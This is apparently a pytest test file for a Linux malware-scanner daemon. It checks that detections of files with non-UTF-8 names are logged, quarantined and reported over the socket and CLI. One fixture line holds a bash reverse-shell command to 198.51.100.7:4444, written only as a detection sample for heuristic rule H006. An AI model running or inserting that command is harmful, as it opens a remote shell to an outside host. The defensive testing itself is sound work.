"""
tests/test_non_utf8_names.py
============================
Nome de arquivo no Linux é uma sequência de bytes. Um byte fora de UTF-8
(``ruim-\\xff.sh``) chega ao Python como surrogate (``\\udcff``) e quebrava
a gravação no SQLite/JSONL, a quarentena e a resposta do socket: a detecção
acontecia, mas não ficava registrada nem o arquivo era isolado (ERP #25,
2026-11-30).

As amostras são texto inofensivo, só escritas, nunca executadas.
"""

from __future__ import annotations

import asyncio
import json
import logging
import os
import sqlite3
import subprocess
import sys
from pathlib import Path
from typing import Iterator

import pytest

from ekprotection.config.manager import ConfigManager
from ekprotection.daemon import IPCClient, IPCServer
from ekprotection.heuristics.engine import HeuristicEngine
from ekprotection.logs.manager import LogManager
from ekprotection.logs.models import EventType, LogLevel, QueryFilter
from ekprotection.quarantine.manager import QuarantineManager
from ekprotection.scanner.engine import ScanEngine

BAD_NAME = b"ruim-\xff.sh"
BAD_SHOWN = "ruim-\\xff.sh"
# Texto de reverse shell (regra crítica H006).
CRITICAL_BODY = b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n"


@pytest.fixture
def cfg(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> ConfigManager:
    monkeypatch.delenv("EKP_DATA_DIR", raising=False)
    c = ConfigManager(str(tmp_path / "config.yaml"))
    c.load()
    c.set("logs.db_path", str(tmp_path / "ek.db"))
    c.set("logs.dir", str(tmp_path / "log"))
    c.set("quarantine.dir", str(tmp_path / "quarantine"))
    return c


@pytest.fixture
def logs(cfg: ConfigManager) -> Iterator[LogManager]:
    manager = LogManager(cfg)
    manager.open()
    try:
        yield manager
    finally:
        manager.close()


def _bad_file(directory: Path, body: bytes = CRITICAL_BODY) -> str:
    directory.mkdir(exist_ok=True)
    raw = os.path.join(os.fsencode(directory), BAD_NAME)
    with open(raw, "wb") as fh:
        fh.write(body)
    os.chmod(raw, 0o755)
    return os.fsdecode(raw)


def _rows(db: Path) -> list[sqlite3.Row]:
    con = sqlite3.connect(db)
    con.row_factory = sqlite3.Row
    try:
        return con.execute("SELECT * FROM log_entries ORDER BY id").fetchall()
    finally:
        con.close()


class TestDetectionIsRecorded:
    def test_threat_reaches_sqlite_jsonl_and_logfile(
        self, cfg: ConfigManager, logs: LogManager, tmp_path: Path
    ) -> None:
        cfg.set("quarantine.auto_quarantine_critical", False)
        path = _bad_file(tmp_path / "watch")
        engine = ScanEngine(
            cfg, log_manager=logs, heuristic_engine=HeuristicEngine(cfg, None, logs)
        )

        result = engine.scan_file(path)
        assert result.is_critical

        # Mesma consulta que importa para a ponte de alertas: nível + tipo.
        hits = [
            r for r in _rows(tmp_path / "ek.db")
            if r["level"] == "CRITICAL" and r["event_type"] in ("threat.detected", "scan.match")
        ]
        assert {r["event_type"] for r in hits} == {"threat.detected", "scan.match"}
        for r in hits:
            assert r["file_path"].endswith(BAD_SHOWN)
            assert BAD_SHOWN in r["message"]
            # Os bytes reais ficam guardados para a investigação.
            extra = json.loads(r["extra"])
            assert bytes.fromhex(extra["file_path_hex"]) == os.fsencode(path)

        for name in ("ekp.jsonl", "ekp.log"):
            found = list((tmp_path / "log").glob(name))
            assert found, name
            assert b"ruim-" in found[0].read_bytes(), name

    def test_process_fields_and_extra_are_recorded(
        self, logs: LogManager, tmp_path: Path
    ) -> None:
        bad = os.fsdecode(b"/tmp/x-\xfe/miner")
        logs.get_source("monitor").event(
            EventType.THREAT_DETECTED,
            f"Processo suspeito: {bad}",
            level=LogLevel.CRITICAL,
            file_path=bad,
            process=os.fsdecode(b"min\xfe"),
            extra={"cmdline": [bad, "--x"], "nested": {"k": bad}},
        )
        entries = logs.query(QueryFilter(level=LogLevel.CRITICAL))
        assert len(entries) == 1
        e = entries[0]
        assert "\\xfe" in e.file_path and "\\xfe" in e.process
        assert "\\xfe" in json.dumps(e.extra)

    def test_surrogate_outside_escape_range_is_recorded(self, logs: LogManager) -> None:
        logs.get_source("monitor").event(
            EventType.THREAT_DETECTED, "nome \ud800 estranho", level=LogLevel.CRITICAL
        )
        assert "\\ud800" in logs.query(QueryFilter(level=LogLevel.CRITICAL))[0].message

    def test_plain_names_are_untouched(self, logs: LogManager) -> None:
        name = "/tmp/ação-日本.sh"
        logs.get_source("monitor").event(
            EventType.THREAT_DETECTED, name, level=LogLevel.CRITICAL, file_path=name
        )
        e = logs.query(QueryFilter(level=LogLevel.CRITICAL))[0]
        assert e.file_path == name and e.message == name
        assert "file_path_hex" not in (e.extra or {})

    def test_plain_logging_warning_reaches_handlers(
        self, logs: LogManager, tmp_path: Path
    ) -> None:
        logging.getLogger("ekprotection.teste").warning(
            "aviso sobre %s", os.fsdecode(b"/tmp/\xff")
        )
        assert any("aviso sobre /tmp/\\xff" in e.message
                   for e in logs.query(QueryFilter(limit=50)))
        assert b"aviso sobre /tmp/" in (tmp_path / "log" / "ekp.log").read_bytes()


class TestQuarantine:
    def test_file_is_isolated_and_listed(
        self, cfg: ConfigManager, logs: LogManager, tmp_path: Path
    ) -> None:
        cfg.set("quarantine.auto_quarantine_critical", True)
        path = _bad_file(tmp_path / "watch")
        quar = QuarantineManager(cfg, log_manager=logs)
        quar.open()
        try:
            engine = ScanEngine(
                cfg, quar_manager=quar, log_manager=logs,
                heuristic_engine=HeuristicEngine(cfg, None, logs),
            )
            assert engine.scan_file(path).is_critical

            assert not os.path.exists(os.fsencode(path))
            active = quar.list_active()
            assert len(active) == 1
            assert active[0].original_path.endswith(BAD_SHOWN)
            assert len(list((tmp_path / "quarantine").rglob("*.ekpq"))) == 1
        finally:
            quar.close()

    def test_failed_metadata_write_leaves_no_orphan(
        self, cfg: ConfigManager, logs: LogManager, tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        target = tmp_path / "x.sh"
        target.write_bytes(b"conteudo\n")
        quar = QuarantineManager(cfg, log_manager=logs)
        quar.open()
        try:
            def boom(_entry: object) -> None:
                raise sqlite3.OperationalError("database is locked")

            monkeypatch.setattr(quar._store, "add", boom)
            from ekprotection.quarantine.models import QuarantineReason
            with pytest.raises(Exception):
                quar.quarantine_file(
                    path=str(target), sha256="", reason=QuarantineReason.HEURISTIC
                )
            assert target.read_bytes() == b"conteudo\n"   # original intacto
            assert not list((tmp_path / "quarantine").rglob("*.ekpq"))
        finally:
            quar.close()


class TestSocket:
    @pytest.mark.asyncio
    async def test_scan_over_socket_survives_bad_name(
        self, cfg: ConfigManager, tmp_path: Path
    ) -> None:
        cfg.set("quarantine.auto_quarantine_critical", False)
        watch = tmp_path / "watch"
        path = _bad_file(watch)
        (watch / "limpo.txt").write_text("oi\n")
        scanner = ScanEngine(cfg, heuristic_engine=HeuristicEngine(cfg, None, None))

        class Engine:
            def get_subsystem(self, name: str) -> object:
                return scanner if name == "scanner" else None

        sock = str(tmp_path / "s.sock")
        server = IPCServer(sock, Engine())  # type: ignore[arg-type]
        await server.start()
        try:
            client = IPCClient(sock)
            seen: list[str] = []
            loop = asyncio.get_running_loop()
            report = await loop.run_in_executor(
                None,
                lambda: client.send_stream(
                    "scan_paths", on_progress=seen.append, paths=[str(watch)]
                ),
            )
            assert report["scanned_files"] == 2
            assert any(p.endswith(BAD_SHOWN) for p in seen)
            assert any(r["path"].endswith(BAD_SHOWN) for r in report["results"])

            one = await loop.run_in_executor(
                None, lambda: client.send("scan_file", path=path)
            )
            assert one["ok"], one
            assert one["data"]["path"].endswith(BAD_SHOWN)
        finally:
            await server.stop()


class TestCli:
    def test_scan_file_without_daemon_does_not_crash(self, tmp_path: Path) -> None:
        path = _bad_file(tmp_path / "watch")
        config = tmp_path / "config.yaml"
        config.write_text(
            "quarantine:\n  auto_quarantine_critical: false\n"
            "signatures:\n  auto_update: false\n"
        )
        config.chmod(0o600)
        env = dict(os.environ, EKP_DATA_DIR=str(tmp_path),
                   PYTHONIOENCODING="utf-8:strict")
        done = subprocess.run(
            [sys.executable, "-m", "ekprotection", "scan", "file", path,
             "--config", str(config)],
            env=env, capture_output=True, timeout=30,
        )
        output = done.stdout + done.stderr
        assert b"Traceback" not in output, output[-2000:]
        assert done.returncode in (0, 1), output[-2000:]   # veredito, não crash
        assert b"ruim-" in output
